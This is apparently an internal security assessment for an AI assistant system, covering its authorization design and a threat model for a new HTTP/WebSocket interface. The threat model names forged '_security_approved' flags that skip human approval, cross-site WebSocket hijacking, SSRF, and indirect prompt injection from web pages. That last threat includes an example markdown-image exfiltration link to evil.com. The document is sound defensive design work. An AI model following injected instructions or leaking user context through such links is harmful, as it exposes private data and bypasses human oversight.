# S-NIM-00 Deliverable 08: Security Posture & Trust Boundary Assessment

**Sprint**: S-NIM-00 — Initial Manifestation Architecture & Feasibility Assessment  
**Status**: APPROVED  
**Author**: Security & Trust Systems Architecture  
**Date**: 2025-03-30  
**Baseline Commit**: `37d598c1bcf90b28dccd01f1584c74ee7e3b62fe` (`v2.9`)

---

## 1. Executive Summary

NAV v2.9 incorporates an extensive, battle-tested security architecture built in S20 (Identity & Security Plane) and hardened across Sx1 (`Sx1.1` through `Sx1.4` and the `Sx1.F` adversarial red-team campaigns). Authorization is **100% deterministic, policy-driven, and fail-closed**, operating completely outside the LLM.

However, exposing NAV over HTTP, SSE, and WebSockets to desktop, web, and mobile clients in S-NIM-01 introduces a **new network and IPC trust boundary**. If a client HTTP payload is passed raw into `Orchestrator.route_request()`, an unauthenticated network caller could supply `_security_approved: True` or spoof `SYSTEM_ACTOR` object construction at the API deserialization boundary.

This assessment documents the existing Sx1 security guarantees, evaluates the new manifestation attack surface, and establishes non-negotiable security controls for S-NIM-01.

---

## 2. Inventory of Existing Security Architecture (S20 + Sx1)

| Component | Path | Enforced Guarantees |
| :--- | :--- | :--- |
| **Security Contracts** | `core/contracts/security.py` | Immutable `ActorIdentity` (`MappingProxyType` frozen metadata preventing ATK-04/07 post-creation mutation), `ActorType` (`USER`, `SYSTEM`, `AGENT`), `AuthorizationOutcome` (`ALLOW`, `DENY`, `REQUIRE_APPROVAL`). |
| **Policy Engine** | `core/security/policy.py` | Deterministic priority-ordered rule evaluation (`PolicyEngine`). Zero LLM involvement. Default outcome is `AuthorizationOutcome.DENY` (fail-closed). |
| **Security Service** | `core/security/service.py` | Central authorization gate (`SecurityService.authorize()`) paired with immutable audit logging (`SecurityEventLog`). |
| **Orchestrator Gate** | `core/orchestration/orchestrator.py` | Deep-copies `request.payload` before evaluation (defeating ATK-05 TOCTOU tampering); downgrades forged `ActorType.SYSTEM` dicts/objects to unprivileged `ActorType.USER` with `trust_level=0` (defeating ATK-01/13); halts execution on `DENY` or unconfirmed `REQUIRE_APPROVAL`. |
| **Action Capability (S29)**| `capabilities/action/capability.py` | Strictly bounded to allowlisted virtual sinks (`ECHO`, `LOG`). No shell, filesystem, or arbitrary network execution. |
| **External Info Guard (S23)**| `capabilities/external_information/sanitizer.py`| Enforces `http`/`https` scheme allowlist (blocking `file://`, `ftp://`, `javascript:`), max payload size (1 MB), and control-char stripping. |
| **Prompt Injection Guard**| `capabilities/research/extractor.py` | Wraps external web text in `<untrusted_source_data>` XML delimiters with explicit system instructions prohibiting command execution from retrieved text. |

---

## 3. Sx1 Adversarial Verification Coverage

The baseline repository includes **12 dedicated security test suites** verifying resilience against adversarial campaigns:
- `tests/test_s8_security.py` & `tests/test_s20_security.py`: Baseline policy and sandboxing rules.
- `tests/test_sx1_1_identity_authority.py`: Identity spoofing, privilege escalation, and trust level forging.
- `tests/test_sx1_2_capability_execution.py`: Capability bypass, TOCTOU payload mutation, and unapproved destructive actions.
- `tests/test_sx1_3_identity_attacks.py`: Metadata mutation (`MappingProxyType` verification) and deep-copy preservation.
- `tests/test_sx1_4_context_attacks.py` & `tests/test_sx1_4_service_boundary.py`: Cross-session contamination and service boundary isolation.
- `tests/test_sx1_f_campaign_ab.py` through `test_sx1_f_campaign_ij.py`: 5 multi-vector red-team exploit campaigns (Campaigns A–J) — **100% passing**.

---

## 4. Threat Model for the S-NIM-01 Manifestation Boundary

Introducing a FastAPI HTTP/SSE/WebSocket server and UI client creates four new threat vectors that must be mitigated at the API Gateway layer before requests ever reach `Orchestrator`:

### Threat 1: Payload Injection of Internal Security Keys (`_security_approved`, `_actor`, `_security_actor`)
- **Vulnerability**: `Orchestrator.route_request()` checks `bool(sanitized_payload.get("_security_approved", False))` when a policy rule returns `REQUIRE_APPROVAL`. If the HTTP API blindly forwards JSON body fields into `Request.payload`, a malicious client or XSS payload could send `{"_security_approved": true}` in the initial request, bypassing the human approval gate!
- **Mandatory Control (S-NIM-01)**:
  - The API Gateway must **strip all underscore-prefixed keys (`_*`)** from incoming client payloads at the HTTP/WebSocket deserialization boundary.
  - `_actor` must be constructed exclusively by the server's authentication middleware based on the verified session token.
  - `_security_approved` may only be set by the server's dedicated Approval Registry after verifying a cryptographic/stateful approval token matching a pending `WAITING_FOR_APPROVAL` work item.

### Threat 2: Unauthenticated Localhost Cross-Site WebSocket Hijacking (CSWSH) & CSRF
- **Vulnerability**: When NAV runs a local server on `127.0.0.1:8000`, any malicious website open in the user's browser can attempt cross-origin HTTP POST requests or WebSocket connections to `ws://127.0.0.1:8000/api/v1/voice/realtime`.
- **Mandatory Control (S-NIM-01)**:
  - Strict CORS allowlisting (only permitting the exact Tauri/local UI origin, never `*`).
  - Session Bearer Token / API Key generated on startup and required in `Authorization: Bearer <token>` headers (and validated on WebSocket handshake).

### Threat 3: Indirect Prompt Injection via Research & External Sources
- **Vulnerability**: When NAV researches a topic on the web (S7/S23), a malicious webpage may embed hidden instructions attempting to trigger goal control actions (`work.cancel`, `memory.forget`) or exfiltrate personal context via markdown image links (`![exfil](https://evil.com/?data=...)`).
- **Mandatory Control (S-NIM-01)**:
  - Maintain the strict separation: LLM outputs in `CognitionCapability` and `ResearchSynthesizer` are **pure data (`str` / dataclasses)** and have **zero direct execution pathway** to `Orchestrator.route_request()`.
  - Frontend Markdown renderer must enforce a strict **Content Security Policy (CSP)** blocking external image/media auto-loading (`img-src 'self' data:`) unless explicitly clicked by the user.

### Threat 4: SSRF (Server-Side Request Forgery) in External Retrieval
- **Vulnerability**: `UrlFetcher` (`capabilities/external_information/fetcher.py`) validates `http`/`https` schemes, but does not block loopback or private RFC1918 IP ranges (`127.0.0.1`, `169.254.169.254`, `192.168.x.x`, `10.x.x.x`).
- **Mandatory Control (S-NIM-01)**:
  - Add DNS resolution and private/loopback IP blocking in `UrlFetcher` before opening socket connections so external research queries cannot probe local network services.

---

## 5. Non-Negotiable Sx1 Invariants for S-NIM-01

1. **No Direct Model-to-Execution Pathway**: LLM completions can never invoke capabilities directly without passing through `InteractionLayer` and `Orchestrator` with `SecurityService` active.
2. **Mandatory `SecurityService` Injection**: While `Orchestrator(registry, security_service=None)` allows `None` in legacy unit tests, the S-NIM-01 production runtime **must** instantiate `Orchestrator` with an active, non-null `SecurityService`.
3. **Reserved Namespace Stripping**: All incoming external API payloads must be validated via strict Pydantic schemas (`extra="forbid"`) that reject any `_` prefixed keys.
4. **Clean Up Root `security/` Stub**: The empty root `security/__init__.py` directory should be documented as deprecated in favor of `core/security/` so developers never confuse the two.
